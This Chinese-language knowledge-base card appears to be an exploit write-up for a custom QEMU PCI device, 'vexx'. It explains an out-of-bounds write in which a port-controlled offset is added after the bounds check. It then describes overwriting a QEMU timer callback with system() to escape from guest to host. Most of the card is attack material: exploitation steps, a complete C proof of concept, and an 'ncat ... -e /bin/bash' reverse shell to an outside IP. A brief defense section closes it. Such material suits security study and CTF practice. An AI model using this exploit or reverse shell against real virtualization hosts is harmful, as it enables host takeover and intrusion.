---
id: binary-pwn-sandbox-escape-qemu-vexx-cmb-offset-oob-timer-callback-escape
title: QEMU vexx 设备 CMB MMIO 偏移越界写：长度检查后才叠加端口可控 offset，覆盖 dma_timer 回调 cb 为 system 完成虚拟化逃逸
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: qemu-vexx-cmb-offset-oob-timer-callback-escape
tags:
- qemu
- virtualization
- escape
- pci
- mmio
- ioport
- oob
- timer
- function-pointer
- sandbox-escape
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1163
  verified_at: '2026-12-13T14:35:52+08:00'
  notes: 已对照原文与14张截图核对：vexx_class_init 的 0x11e9/0x1234、BAR0 0x1000 与 BAR1 0x4000、vexx_cmb_write 先检查 0x100 再叠加端口 0x240 控制的 offset、dma_timer 的 cb/opaque 偏移 0x39/0x41、mmio 0x98 触发 timer_mod 与原文一致；已按反编译截图修正端口对应偏移为 0xb8c/0xb84/0xb88、写入掩码为 0x0fffffff（越界上限约 256MB）
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-qemu-vexx-cmb-offset-oob-timer-callback-escape/
draft: false
kb_aliases:
- vexx 设备逃逸
- QEMU vexx
- CMB MMIO 越界写
- dma_timer 回调劫持
- timer_mod 触发逃逸
- 端口 0x240 offset
- QEMU 设备虚拟化逃逸
---

## 一句话结论

QEMU 自定义 PCI 设备 `vexx` 的 CMB MMIO 写回调 `vexx_cmb_write` 先检查 `param_2 <= 0x100`，之后才把 guest 通过 I/O 端口 0x240 写入的 offset 加到 `param_2` 上，导致越界写偏移最大约 256MB（写入下标按 0x0fffffff 掩码）；guest 内 root 把 memorymode（端口 0x230）设为 1、offset 设为 0xFF 后，用 mmap 的 BAR1 写数据即可覆盖设备状态结构里 `dma_timer` 的 `cb`/`opaque`（回调函数指针与其参数），再写 BAR0 的 0x98 触发 `timer_mod`，定时器到期以 `cb(opaque)` 形式调用 `system("ncat ... -e /bin/bash")`，在宿主 qemu 进程执行命令完成虚拟机逃逸。

## 原理

- **设备运行在宿主用户态**：`pci_vexx_realize` 注册两个 MMIO 区（`vexx-mmio` 0x1000 → BAR0、`vexx-cmb` 0x4000 → BAR1）与 I/O 端口（0x230/0x240/0x250 等），回调 `vexx_mmio_read/write`、`vexx_cmb_read/write`、`vexx_ioport_read/write` 全部在宿主 qemu 进程上下文执行；设备代码的越界写直接作用于宿主进程内存。
- **端口控制写位置与模式**：`vexx_ioport_write` 中，写端口 0x240 设置 `state+0xb8c`（offset），写 0x230 设置 `state+0xb84`（memorymode），写 0x250 设置 `state+0xb88`。
- **检查与使用顺序错误**：`vexx_cmb_write` 的反编译逻辑为
  `if (0x100 < param_2) return;  param_2 = (u32)(param_2 + *(int *)(state + 0xb8c));  *(u64 *)(state + 0xb90 + (param_2 & 0x0fffffff)) = value;`
  即先确认地址在 0x100 内，再叠加 guest 可控 offset，最终写入 `state+0xb90+param_2+offset`。offset 取 0xFF、param_2 取目标相对偏移，写入点就移到缓冲区之外。memorymode 的 bit0 选择这条带 offset 的分支（写 0x230=1）。
- **覆盖 QEMU 定时器回调**：设备结构里嵌有 `QEMUTimer dma_timer`，`pci_vexx_realize` 中 `timer_init_full(&state->dma_timer, ..., vexx_dma_timer, state)` 注册回调 `vexx_dma_timer` 与 opaque=state；`vexx_mmio_write` 在寄存器 0x98 处调用 `timer_mod(&dma_timer, expire)`。gdb 读出结构布局后可知：以 `req_buf+0xff` 为写起点，`cb` 在 +0x39、`opaque` 在 +0x41，分别写入目标函数地址（如宿主 libc 的 `system`）与命令字符串指针，注册的“定时器回调”就变成了攻击者的函数调用。
- **触发与命令**：exp 先用 `strcpy(cmb+0x59, "ncat 192.168.0.100 9999 -e /bin/bash")` 把命令经同一 OOB 通道写进 `dma_buf` 区，把 `cb` 写成 `system`、`opaque` 写成命令地址，最后写 `mmio+0x98` 触发 `timer_mod`；定时器到期时调用 `system(opaque)`，宿主执行 `ncat` 反弹 shell。
- **攻击前提**：guest 需 root 以 `ioperm` 访问 0x230/0x240 端口并 mmap sysfs `resource0/resource1`；exploit 直接使用固定的 `system` 地址 0x7ffff79dd290，依赖目标环境地址可预测（未见泄露步骤，实际利用通常需要先 OOB 读泄 libc/堆或利用固定映射）。

## 触发条件

- QEMU 构建包含 `vexx` 自定义 PCI 设备（`lspci` 显示 `1234:11e9`，Class 00ff；`-device vexx`），设备代码位于 `hw/misc/vexx.c`（原文环境基于 qemu 4.0.0 源码树）。
- guest 内能访问该 PCI 设备并可 `open/mmap` `/sys/devices/pci0000:00/0000:00:04.0/resource0|resource1`（通常需要 guest root）。
- guest root 可用 `ioperm/outb` 操作 0x230（memorymode）与 0x240（offset）。
- 宿主地址可预测或已泄露：本例直接硬编码 libc `system` 地址 0x7ffff79dd290（未演示泄露，若宿主 ASLR 开启需先做 OOB 读）。
- QEMU 未启用会阻断端口 I/O/设备镜像的 sandbox 策略（如 `-sandbox`、seccomp），宿主进程可执行 `system`。

## 利用步骤

1. guest 内 `lspci` 找到 `1234:11e9`（00:04.0），确认 `/sys/devices/pci0000:00/0000:00:04.0/resource0`（4096=0x1000，vexx_mmio）与 `resource1`（16384=0x4000，vexx_cmb）。
2. 调试阶段：launch.sh 加 `-s`，宿主 gdb 连 `target remote <host>:1234`，查看设备状态结构体，确认 `dma_timer.cb/opaque` 与 `req_buf+0xff` 的相对偏移（原文 0x39/0x41），以及目标函数的运行时地址。
3. 编写 guest exploit：`ioperm(0x240,3,1)`、`ioperm(0x230,3,1)`；`outb(0xFF,0x240)` 设 offset、`outb(0x1,0x230)` 设 memorymode=1；`mmap` resource0/resource1。
4. 通过 CMB 映射写命令字符串（如 `ncat <ip> <port> -e /bin/bash`）到 dma_buf 区；用同一通道在 `cb` 偏移写 `system` 地址、在 `opaque` 偏移写命令字符串的宿主地址。
5. 写 `mmio + 0x98 = 1` 触发 `timer_mod`；定时器到期调用 `system(opaque)`，宿主回连 shell。
6. 清理/复原环境（测试用）。

## PoC

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/io.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <sys/mman.h>
#include <fcntl.h>

#define OFF_PORT 0x240
#define MOD_PORT 0x230

int main(int argc, char *argv[]) {
    if (ioperm(OFF_PORT, 3, 1)) exit(1);
    if (ioperm(MOD_PORT, 3, 1)) exit(2);

    outb(0xFF, OFF_PORT);   // offset = 0xFF
    outb(0x1, MOD_PORT);    // memorymode = 1，进入“检查后加 offset”分支

    int cfd = open(argv[1], O_RDWR|O_SYNC);   // resource1 (vexx_cmb, 0x4000)
    int mfd = open(argv[2], O_RDWR|O_SYNC);   // resource0 (vexx_mmio, 0x1000)
    void *cmb  = mmap(NULL, 0x4000, PROT_READ|PROT_WRITE, MAP_SHARED, cfd, 0);
    void *mmio = mmap(NULL, 0x1000, PROT_READ|PROT_WRITE, MAP_SHARED, mfd, 0);

    // 命令字符串（经 OOB 通道写入 dma_buf）
    strcpy((cmb + 0x59), "ncat 192.168.0.100 9999 -e /bin/bash");
    // cb 槽写 system 地址（本地环境值，实际需按目标泄露/计算）
    *(u_int64_t *)(cmb + atoi(argv[3])) = 0x7ffff79dd290;
    // opaque 槽写命令字符串的宿主地址（gdb 读出 dma_buf 地址）
    *(u_int64_t *)(cmb + atoi(argv[4])) = 0x55555739b678;
    // 写 mmio 0x98 触发 timer_mod
    *(u_int64_t *)(mmio + atoi(argv[5])) = 0x1;
    exit(0);
}
```

调用：`./exp /sys/devices/pci0000:00/0000:00:04.0/resource1 /sys/devices/pci0000:00/0000:00:04.0/resource0 <cb_off> <opaque_off> <trigger_off>`；原文在 gdb 中量得 `req_buf+0xff`（0x55555739b61f）到 `cb`（0x55555739b658）为 0x39、到 `opaque`（0x55555739b660）为 0x41，触发寄存器 0x98、命令地址 0x55555739b678、system 0x7ffff79dd290 均为该环境实测值。

## 变体与关联

- **同类 QEMU 设备 OOB → 函数指针**：`[[binary-pwn-sandbox-escape-qemu-pci-mmio-oob-function-pointer-escape]]`（ccb-dev 的 `buffer[index]` 无边界检查，改 `log_handler`/dprintf 为 system）；本卡的区别是 bug 形态为“长度检查后才叠加端口可控 offset”且劫持对象是 `QEMUTimer.cb`，触发走 `timer_mod`。
- **其他 QEMU 逃逸面**：`[[binary-pwn-sandbox-escape-qemu-tulip-descriptor-length-oob-function-pointer]]`、`[[binary-pwn-sandbox-escape-qemu-vimu-mmio-arbitrary-free-tcache-free-hook]]`、`[[cve-2020-14364-qemu-ehci-usb-oob-arbitrary-rw-escape]]`。
- **通用模式**：guest 通过 sysfs resource 映射 MMIO、经设备回调在宿主进程内制造 OOB 写并劫持函数指针；偏移/地址均可借 OOB 读泄露（本例未演示，硬编码地址）。

## 检测与防御

- **设备实现**：先合并 `addr + offset` 再统一做范围检查（或用 `address_space` 访问长度校验），对 memorymode/offset 端口值做合法性校验；QEMUTimer 等含函数指针的结构不要与 guest 可写缓冲同结构相邻（可加隔离 padding/常数校验）。
- **部署**：QEMU 以最小权限运行并启用 `-sandbox`/seccomp 限制设备 I/O；生产不加载自定义/未审计设备；宿主开启 ASLR，内核/用户态地址随机化降低硬编码地址利用成功率。
- **检测**：guest 对 0x230/0x240 等自定义端口和 `resource0/resource1` 的异常访问；qemu 进程出现 `system/execve` 子进程或对外连接；设备回调发生大 offset MMIO 写（可在 QEMU trace 中监控）。
